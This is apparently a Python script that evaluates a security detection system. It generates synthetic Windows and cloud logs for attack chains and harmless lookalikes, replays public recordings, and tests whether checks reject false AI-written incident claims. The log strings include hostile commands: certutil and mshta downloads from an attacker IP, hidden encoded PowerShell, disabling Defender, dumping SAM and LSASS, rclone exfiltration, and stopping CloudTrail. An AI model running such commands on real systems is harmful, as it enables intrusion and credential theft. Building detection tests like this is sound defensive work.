"""Phase 4 evaluation: new attacks, harmless lookalikes, alias matching, public recordings and AI claims.

The cases were written before any result was seen, and include techniques CAID has no rule for.
Do not tune CAID on them. If you change the rules because of a miss here, use a new --seed and new cases.

  python simulator/evaluate_phase4.py aliases                       writes eval_aliases.sql for the test database
  python simulator/evaluate_phase4.py detect --url URL              attacks, harmless cases, public recordings
  python simulator/evaluate_phase4.py alias --label on --url URL    alias cases (run again with aliases off)
  python simulator/evaluate_phase4.py claims                        40 AI claims through the Falsifiers
"""
import argparse
import json
import os
import random
import sys
from datetime import datetime, timedelta, timezone

from caid_client import DEFAULT_URL, client, send_batch

HERE = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.join(HERE, "data", "phase4_results.json")
SYS = "C:\\Windows\\System32\\"
PS = SYS + "WindowsPowerShell\\v1.0\\powershell.exe"
STAMP = "%Y-%m-%dT%H:%M:%SZ"


class Case:
    """Builds the logs of one situation for one invented person."""

    def __init__(self, rng, number, day):
        self.rng, self.n, self.logs, self.background = rng, number, [], []
        self.user, self.pc, self.server = f"p4user{number:03d}", f"PC{number:03d}", f"APP{number:03d}"
        self.ip, self.evil = f"10.77.{number % 250}.20", f"45.{rng.randint(60, 90)}.{number % 250}.{rng.randint(2, 250)}"
        self.now = datetime.fromisoformat(day).replace(tzinfo=timezone.utc) + timedelta(minutes=rng.randint(0, 600))
        for d in range(1, 5):
            for h in (0, 3):
                when = self.now - timedelta(days=d, hours=h)
                self.background.append(self._windows(4624, when, self.pc, "Security", TargetUserName=self.user,
                                                     LogonType="3", IpAddress=self.ip))
                self.background.append(self._cloud("DescribeInstances", "ec2", when, self.ip, None, {}))

    def wait(self, low, high):
        self.now += timedelta(minutes=self.rng.uniform(low, high))

    def _id(self):
        return f"P4-{self.n}-{len(self.logs) + len(self.background)}"

    def _windows(self, event, when, host, channel, **fields):
        return {"event_id": self._id(), "EventID": event, "Channel": channel, "Hostname": f"{host}.corp.test",
                "@timestamp": when.strftime(STAMP), **fields}

    def _cloud(self, name, service, when, ip, params, extra):
        return {"eventID": self._id(), "eventTime": when.strftime(STAMP), "eventSource": f"{service}.amazonaws.com",
                "eventName": name, "sourceIPAddress": ip, "requestParameters": params,
                "userIdentity": {"type": "IAMUser", "userName": self.user}, **extra}

    def security(self, event, host=None, **fields):
        self.logs.append(self._windows(event, self.now, host or self.pc, "Security", **fields))

    def sysmon(self, event, host=None, **fields):
        self.logs.append(self._windows(event, self.now, host or self.pc, "Microsoft-Windows-Sysmon/Operational",
                                       User=f"CORP\\{self.user}", **fields))

    def process(self, image, command, parent=SYS + "cmd.exe", host=None):
        self.sysmon(1, host, Image=image, CommandLine=command, ParentImage=parent)

    def cloud(self, name, service="iam", ip=None, params=None, **extra):
        self.logs.append(self._cloud(name, service, self.now, ip or self.evil, params, extra))

    def plain(self, source, action, asset, ip=None, **extra):
        self.logs.append({"event_id": self._id(), "timestamp": self.now.strftime(STAMP), "source_system": source,
                          "username": self.user, "ip_address": ip or self.ip, "target": asset, "event_name": action,
                          "outcome": "success", **extra})

    def login(self, ok, ip, host=None, user=None):
        self.security(4624 if ok else 4625, host, TargetUserName=user or self.user, LogonType="3", IpAddress=ip)


# ---- Attack steps by stage. Names ending in _x are techniques CAID had no rule for when this was written.
def brute_force(c):
    for _ in range(c.rng.randint(6, 20)):
        c.login(False, c.evil); c.wait(0.1, 0.6)
    c.login(True, c.evil)
def slow_guessing_x(c):
    for _ in range(6):
        c.login(False, c.evil); c.wait(12, 20)
    c.login(True, c.evil)
def spraying(c):
    for i in range(c.rng.randint(7, 12)):
        c.login(False, c.evil, user=f"p4spray{c.n}x{i}"); c.wait(0.1, 0.8)
    c.login(True, c.evil)
def macro(c): c.process(SYS + "cmd.exe", "cmd /c start /b tmp.bat", "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE")
def fake_download(c): c.process(f"C:\\Users\\{c.user}\\Downloads\\Invoice_{c.n}.exe", f"Invoice_{c.n}.exe", "C:\\Windows\\explorer.exe")
def stolen_password_x(c): c.login(True, c.evil)
def iso_shortcut_x(c): c.process(SYS + "rundll32.exe", "rundll32.exe D:\\docs.dll,Start", "C:\\Windows\\explorer.exe")

def encoded_ps(c): c.process(PS, "powershell.exe -w hidden -enc " + "SQBFAFgA" * 8)
def certutil_x(c): c.process(SYS + "certutil.exe", f"certutil -urlcache -split -f http://{c.evil}/a.txt C:\\ProgramData\\a.dll")
def web_mshta(c): c.process(SYS + "mshta.exe", f"mshta http://{c.evil}/x.hta")
def new_task(c): c.process(SYS + "schtasks.exe", "schtasks /create /sc minute /tn Upd /tr \"powershell -f C:\\ProgramData\\u.ps1\"")
def defender_off_x(c): c.process(PS, "powershell Set-MpPreference -DisableRealtimeMonitoring $true")

def lsass_tool(c): c.sysmon(10, SourceImage=f"C:\\Users\\{c.user}\\AppData\\Local\\Temp\\svc.exe", TargetImage=SYS + "lsass.exe", GrantedAccess="0x1010")
def lsass_task_manager(c): c.sysmon(11, Image=SYS + "Taskmgr.exe", TargetFilename=f"C:\\Users\\{c.user}\\AppData\\Local\\Temp\\lsass.DMP")
def sam_copy(c): c.process(SYS + "reg.exe", "reg save hklm\\sam C:\\ProgramData\\s.hiv")
def admin_group(c): c.security(4732, SubjectUserName=c.user, TargetUserName="Administrators")
def kerberoast_x(c): c.security(4769, SubjectUserName=c.user, ServiceName="svc_sql", TicketEncryptionType="0x17")
def dcsync_x(c): c.security(4662, SubjectUserName=c.user, Properties="{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}")

def psexec(c): c.process("C:\\Windows\\PSEXESVC.exe", "PSEXESVC.exe", SYS + "services.exe", host=c.server)
def wmi(c): c.process(SYS + "wbem\\WMIC.exe", f"wmic /node:{c.server} process call create \"cmd /c hostname\"")
def many_hosts(c):
    for i in range(6):
        c.login(True, c.ip, host=f"SRV{c.n}X{i}"); c.wait(1, 6)
def winrm_x(c): c.process(SYS + "cmd.exe", "cmd /c whoami /all", SYS + "wsmprovhost.exe", host=c.server)

def big_db_read(c): c.plain("database", "Select", f"DB-{c.n}", rows_read=c.rng.randint(8000, 90000))
def big_upload(c): c.plain("network", "HttpsTraffic", f"EXT-{c.n}", bytes_out=c.rng.randint(20_000_000, 900_000_000))
def rclone_x(c): c.process("C:\\ProgramData\\rclone.exe", "rclone copy D:\\finance remote:bk --transfers 16")

def cloud_login(c): c.cloud("ConsoleLogin", "signin", additionalEventData={"MFAUsed": "No"}, responseElements={"ConsoleLogin": "Success"})
def cloud_admin(c): c.cloud("AttachUserPolicy", params={"userName": c.user, "policyArn": "arn:aws:iam::aws:policy/AdministratorAccess"})
def cloud_key(c): c.cloud("CreateAccessKey", params={"userName": "breakglass"})
def cloud_inline_x(c): c.cloud("PutUserPolicy", params={"userName": c.user, "policyDocument": "{\"Effect\":\"Allow\",\"Action\":\"*\",\"Resource\":\"*\"}"})
def cloud_blind(c): c.cloud(c.rng.choice(["StopLogging", "DeleteTrail"]), "cloudtrail")
def cloud_events_x(c): c.cloud("PutEventSelectors", "cloudtrail", params={"eventSelectors": []})
def cloud_share(c): c.cloud("ModifySnapshotAttribute", "ec2", params={"createVolumePermission": {"add": {"items": [{"userId": "9"}]}}})
def cloud_bucket_x(c): c.cloud("PutBucketPolicy", "s3", params={"bucketPolicy": {"Statement": [{"Principal": "*", "Effect": "Allow"}]}})
def cloud_secrets_x(c):
    for _ in range(25):
        c.cloud("GetSecretValue", "secretsmanager"); c.wait(0.05, 0.3)


ON_PREM = [[brute_force, slow_guessing_x, spraying, macro, fake_download, stolen_password_x, iso_shortcut_x],
           [encoded_ps, certutil_x, web_mshta, new_task, defender_off_x],
           [lsass_tool, lsass_task_manager, sam_copy, admin_group, kerberoast_x, dcsync_x],
           [psexec, wmi, many_hosts, winrm_x], [big_db_read, big_upload, rclone_x]]
CLOUD = [[cloud_login, cloud_login, brute_force], [cloud_admin, cloud_key, cloud_inline_x],
         [cloud_blind, cloud_events_x], [cloud_share, cloud_bucket_x, cloud_secrets_x]]


def attack(rng, number, day):
    c = Case(rng, number, day)
    stages = CLOUD if rng.random() < 0.3 else ON_PREM
    steps = [rng.choice(stage) for stage in stages]
    for skipped in rng.sample(range(1, len(steps)), rng.choice([0, 1, 2] if len(steps) > 4 else [0, 1])):
        steps[skipped] = None  # the attacker skips it, or that log is missing
    steps = [s for s in steps if s]
    if rng.random() < 0.3 and len(steps) > 2:
        steps[1], steps[2] = steps[2], steps[1]
    slow = rng.random() < 0.2
    for step in steps:
        step(c)
        c.wait(40, 100) if slow else c.wait(1, 30)
    return c, " > ".join(s.__name__ for s in steps) + ("  [slow]" if slow else "")


# ---- Harmless situations that resemble attacks.
def h_forgot(c):
    for _ in range(c.rng.randint(5, 8)):
        c.login(False, c.ip); c.wait(0.3, 1)
    c.login(True, c.ip)
def h_travel(c): c.login(True, c.evil); c.wait(5, 20); c.cloud("DescribeInstances", "ec2")
def h_travel_work(c):
    c.login(True, c.evil)
    for i in range(6):
        c.wait(3, 15); c.plain("network", "HttpsTraffic", f"WIKI{i % 2}", c.evil, bytes_out=c.rng.randint(2000, 60000))
def h_installer(c): c.process(f"C:\\Users\\{c.user}\\Downloads\\TeamsSetup.exe", "TeamsSetup.exe", "C:\\Windows\\explorer.exe")
def h_installer_online(c):
    h_installer(c); c.wait(0.1, 1)
    c.sysmon(3, Image=f"C:\\Users\\{c.user}\\Downloads\\TeamsSetup.exe", Initiated="true", SourceIp=c.ip,
             DestinationIp="52.113.194.132", DestinationPort="443")
def h_admin_ps(c):
    for _ in range(4):
        c.process(PS, "powershell.exe -NoProfile -File C:\\Scripts\\inventory.ps1", SYS + "svchost.exe"); c.wait(1, 9)
def h_managed_ps(c): c.process(PS, "powershell.exe -NoProfile -EncodedCommand " + "RwBlAHQA" * 6, "C:\\Program Files (x86)\\Ansible\\agent.exe")
def h_backup(c):
    c.process("C:\\Program Files\\Veeam\\Backup.exe", "Backup.exe /job nightly"); c.wait(1, 5)
    c.plain("network", "HttpsTraffic", "BACKUP", bytes_out=c.rng.randint(200_000_000, 900_000_000))
def h_report(c): c.plain("database", "Select", "REPORTING", rows_read=c.rng.randint(6000, 40000))
def h_patching(c):
    for i in range(6):
        c.login(True, c.ip, host=f"WEB{c.n}X{i}"); c.wait(2, 8)
def h_new_admin(c):
    c.security(4720, SubjectUserName=c.user, TargetUserName="new.admin"); c.wait(1, 4)
    c.security(4732, SubjectUserName=c.user, TargetUserName="Administrators")
def h_onboard(c):
    for name in ("CreateUser", "CreateLoginProfile", "AddUserToGroup"):
        c.cloud(name, ip=c.ip, params={"userName": "joiner"}); c.wait(1, 3)
def h_rotate(c):
    for name in ("CreateAccessKey", "DeleteAccessKey"):
        c.cloud(name, ip=c.ip, params={"userName": c.user}); c.wait(1, 4)
def h_terraform(c):
    for name in ("CreateRole", "PutRolePolicy", "AttachRolePolicy", "CreateFunction"):
        c.cloud(name, ip=c.ip, params={"policyArn": "arn:aws:iam::1:policy/app"}); c.wait(0.1, 1)
def h_task(c): c.process(SYS + "schtasks.exe", "schtasks /create /sc daily /tn Clean /tr \"C:\\Tools\\clean.exe\"")


HARMLESS = [h_forgot, h_travel, h_travel_work, h_installer, h_installer_online, h_admin_ps, h_managed_ps, h_backup,
            h_report, h_patching, h_new_admin, h_onboard, h_rotate, h_terraform, h_task]


def alias_case(rng, number):
    """One person with four account names. The address and computer change at every step."""
    c = Case(rng, 200 + number, "2026-10-05")
    c.background = []
    names = [f"ann{number}.lee{number}", f"ann{number}-admin", f"alee{number}", f"db_alee{number}"]
    c.user = names[0]; brute_force(c); c.wait(4, 15)
    c.user, c.evil = names[1], f"46.1.{number}.9"; cloud_admin(c); c.wait(4, 15)
    c.user, c.pc = names[2], f"OTHER{number}"; encoded_ps(c); c.wait(4, 15)
    c.user, c.ip = names[3], f"10.88.{number}.4"; big_db_read(c)
    return c, names


def run_cases(http, cases):
    """Sends the cases mixed together in time order. Returns, per case, the incidents its events ended up in."""
    logs = [log for c in cases for log in c.background + c.logs]
    logs.sort(key=lambda x: x.get("timestamp") or x.get("@timestamp") or x.get("eventTime"))
    for i in range(0, len(logs), 200):
        send_batch(http, logs[i:i + 200])
    where = {}
    for inc in http.get("/api/incidents").json():
        for e in http.get(f"/api/incidents/{inc['incident_id']}").json()["events"]:
            where[e["event_id"]] = (inc["incident_id"], inc["severity"], e["rule_name"] or "ML")
    ids = [[x.get("event_id") or x.get("eventID") for x in c.logs] for c in cases]
    return [[where[i] for i in case if i in where] for case in ids]


def save(section, data):
    results = {}
    if os.path.exists(OUT):
        with open(OUT, encoding="utf-8") as f:
            results = json.load(f)
    results[section] = data
    with open(OUT, "w", encoding="utf-8") as f:
        json.dump(results, f, indent=2)


def read_logs(path):
    with open(path, encoding="utf-8-sig") as f:
        text = f.read()
    try:
        data = json.loads(text)
        return data if isinstance(data, list) else [data]
    except json.JSONDecodeError:
        return [json.loads(x) for x in text.splitlines() if x.strip()]


def detect(url, seed):
    from replay_recording import load, used_by_rules

    rng = random.Random(seed)
    cases = [("attack", *attack(rng, i, f"2026-10-{5 + i % 20:02d}")) for i in range(30)]
    for i in range(30):
        c = Case(rng, 100 + i, f"2026-10-{5 + i % 20:02d}")
        HARMLESS[i % 15](c)
        cases.append(("harmless", c, HARMLESS[i % 15].__name__))
    with client(url) as http:
        found = run_cases(http, [c for _, c, _ in cases])
        rows = [{"kind": kind, "case": name, "incidents": len({h[0] for h in hits}), "severity": sorted({h[1] for h in hits}),
                 "why": sorted({h[2] for h in hits})} for (kind, _, name), hits in zip(cases, found)]
        for kind in ("attack", "harmless"):
            print(f"\n{kind.upper()}")
            for r in (r for r in rows if r["kind"] == kind):
                print(f"  {r['incidents']}  {r['case']}   {','.join(r['severity'])}   {[w[:34] for w in r['why']][:4]}")
        a, h = ([r for r in rows if r["kind"] == k] for k in ("attack", "harmless"))
        summary = {"attacks": len(a), "found": sum(r["incidents"] > 0 for r in a), "found_as_one_incident": sum(r["incidents"] == 1 for r in a),
                   "harmless": len(h), "false_alarms": sum(r["incidents"] > 0 for r in h)}
        public = {}
        folder = os.path.join(HERE, "data", "public", "otrf_golden_saml")
        for name in ("windows1", "windows2", "cloudtrail", "golden_saml"):
            if name == "golden_saml":
                logs = [x for f in sorted(os.listdir(folder)) if f.endswith(".json") for x in read_logs(os.path.join(folder, f))]
            else:
                logs = [x for x in load(name) if used_by_rules(x)]
            got = set()
            for i in range(0, len(logs), 1000):
                got |= set(send_batch(http, logs[i:i + 1000])["incidentIds"])
            public[name] = len(got)
    summary["public_campaign_incidents"] = public
    print("\n", json.dumps(summary))
    save("detection", {"seed": seed, "summary": summary, "cases": rows})


def alias(url, label):
    rng = random.Random(77)
    with client(url) as http:
        found = run_cases(http, [alias_case(rng, i)[0] for i in range(10)])
    counts = [len({h[0] for h in hits}) for hits in found]
    # A complete story has all four steps (login, cloud admin, PowerShell, database read) in one incident.
    steps = {"BEH": 1, "AWS": 2, "WIN": 3, "GEN": 4}
    whole = 0
    for hits in found:
        per = {}
        for incident, _, why in hits:
            per.setdefault(incident, set()).add(steps.get(why[:3]))
        whole += any({1, 2, 3, 4} <= v for v in per.values())
    result = {"whole_attack_in_one_incident": whole, "of": 10, "incidents_per_attack": counts}
    print(f"aliases {label}: {json.dumps(result)}")
    save(f"alias_{label}", result)


def write_aliases():
    path = os.path.join(HERE, "data", "eval_aliases.sql")
    with open(path, "w", encoding="utf-8") as f:
        for i in range(10):
            for name in alias_case(random.Random(i), i)[1]:
                f.write("INSERT INTO entity_aliases (raw_actor, source_system, resolved_entity_id, display_name, role, department) "
                        f"VALUES ('{name}', 'any', 'EVAL-{i}', 'Ann {i}', 'Test', 'Test');\n")
    print(path)


def claims():
    sys.path.insert(0, os.path.join(HERE, "..", "ml-ai-service"))
    from app.falsifiers import recompute_deterministic_risk, run_plain_code_falsifiers
    from app.models import EventMetrics, InvestigateRequest, NormalizedEventInput

    def build(with_theft):
        steps = [("E1", "09:00", "identity", "john.doe", "ConsoleLogin", "initial_access", "T1078", {}),
                 ("E2", "09:12", "cloud_iam", "john-admin", "AttachUserPolicy", "privilege_escalation", "T1098", {}),
                 ("E3", "09:20", "endpoint", "jdoe", "powershell", "execution", "T1059", {})]
        if with_theft:
            steps.append(("E4", "09:31", "database", "db_jdoe", "Select", "exfiltration", "T1048", {"rows_read": 52400}))
        events = [NormalizedEventInput(
            event_id=i, timestamp=f"2026-10-05T{t}:00Z", source_system=s, raw_actor=who, resolved_entity_id="ENT-1",
            source_ip="185.220.101.14", target_asset_id="SRV-9", action=act, outcome="success", kill_chain_stage=st,
            mitre_technique=m, rule_score=0.8, ml_anomaly_score=0.6, metrics=EventMetrics(**x)) for i, t, s, who, act, st, m, x in steps]
        req = InvestigateRequest(incident_id="C", title="t", primary_entity_id="ENT-1", risk_score=0, severity="HIGH",
                                 blast_radius_hops=1, events=events)
        return req.model_copy(update={"risk_score": recompute_deterministic_risk(req)})

    theft, quiet = build(True), build(False)
    full = ["initial_access", "privilege_escalation", "execution", "exfiltration"]

    def c(kind, req, text, ids=None, stages=None, risk=0):
        return kind, req, text, ids or ["E1", "E2"], stages, req.risk_score + risk

    true = [
        c("ids", theft, "The attacker logged in and raised permissions."),
        c("ids", theft, "Four linked events were found.", ["E1", "E2", "E3", "E4"]),
        c("ids", quiet, "PowerShell ran after the login.", ["E1", "E3"]),
        c("order", theft, "Login, then admin rights, then execution.", stages=full[:3]),
        c("order", theft, "The attack ended with data theft.", stages=full),
        c("order", quiet, "Login came first.", stages=full[:2]),
        c("theft", theft, "Data exfiltration confirmed from the database."),
        c("theft", theft, "Customer data was stolen."),
        c("theft", theft, "The attacker extracted 52,400 rows."),
        c("theft", quiet, "No data exfiltration was observed."),
        c("theft", quiet, "There is no evidence that data was exfiltrated."),
        c("theft", quiet, "Data exfiltration confirmed: no. Only login, permissions and execution were seen."),
        c("risk", theft, "Risk is high."),
        c("risk", theft, "Risk is slightly rounded.", risk=3),
        c("risk", quiet, "Risk matches."),
        c("who", theft, "Accounts john.doe and john-admin were used."),
        c("who", theft, "Activity came from 185.220.101.14."),
        c("technique", theft, "Technique T1098 was used."),
        c("technique", quiet, "Technique T1059 was used on SRV-9."),
        c("number", theft, "52400 rows were read."),
    ]
    false = [
        c("ids", theft, "A further event proves it.", ["E1", "E99"]),
        c("ids", quiet, "Seen in the firewall.", ["FW-1"]),
        c("ids", theft, "See the log.", ["E1", "E2", "E5"]),
        c("order", theft, "Theft came first.", stages=["exfiltration", "initial_access"]),
        c("order", theft, "Execution came before admin rights.", stages=["initial_access", "execution", "privilege_escalation"]),
        c("order", quiet, "The attacker moved to other hosts.", stages=["initial_access", "lateral_movement"]),
        c("theft", quiet, "Data exfiltration confirmed."),
        c("theft", quiet, "Customer data was stolen."),
        c("theft", quiet, "The attacker extracted the customer database."),
        c("theft", quiet, "Sensitive files were copied out of the network."),
        c("theft", quiet, "Data was exfiltrated to an outside server."),
        c("risk", theft, "Risk is far lower.", risk=-40),
        c("risk", quiet, "Risk is far higher.", risk=35),
        c("risk", theft, "Risk is a bit higher.", risk=14),
        c("who", theft, "The account sarah.chen was used."),
        c("who", theft, "Activity came from 91.132.147.80."),
        c("technique", theft, "Technique T1003 was used to dump passwords."),
        c("technique", quiet, "Ransomware technique T1486 was used."),
        c("number", theft, "9,000,000 rows were read."),
        c("number", theft, "The database read took place at 03:15."),
    ]
    rows = []
    for truth, items in ((True, true), (False, false)):
        for kind, req, text, ids, stages, risk in items:
            report = {"executive_summary": text, "cited_event_ids": ids, "reported_risk_score": risk}
            if stages:
                report["stage_sequence"] = stages
            audit, _ = run_plain_code_falsifiers(req, {"hypothesis": text, "cited_event_ids": ids}, report)
            rows.append({"true_claim": truth, "kind": kind, "claim": text, "rejected": not audit.overall_passed})
    summary = {"false_claims_caught": sum(r["rejected"] for r in rows if not r["true_claim"]), "of_false": len(false),
               "true_claims_rejected": sum(r["rejected"] for r in rows if r["true_claim"]), "of_true": len(true)}
    print(json.dumps(summary))
    for r in rows:
        if r["rejected"] == r["true_claim"]:
            print("  WRONG", "true claim rejected:" if r["true_claim"] else "false claim missed:", f"[{r['kind']}]", r["claim"])
    save("claims", {"summary": summary, "cases": rows})


if __name__ == "__main__":
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("step", choices=["aliases", "detect", "alias", "claims"])
    p.add_argument("--url", default=DEFAULT_URL)
    p.add_argument("--label", default="on")
    p.add_argument("--seed", type=int, default=2026)
    a = p.parse_args()
    if a.step == "aliases":
        write_aliases()
    elif a.step == "detect":
        detect(a.url, a.seed)
    elif a.step == "alias":
        alias(a.url, a.label)
    else:
        claims()
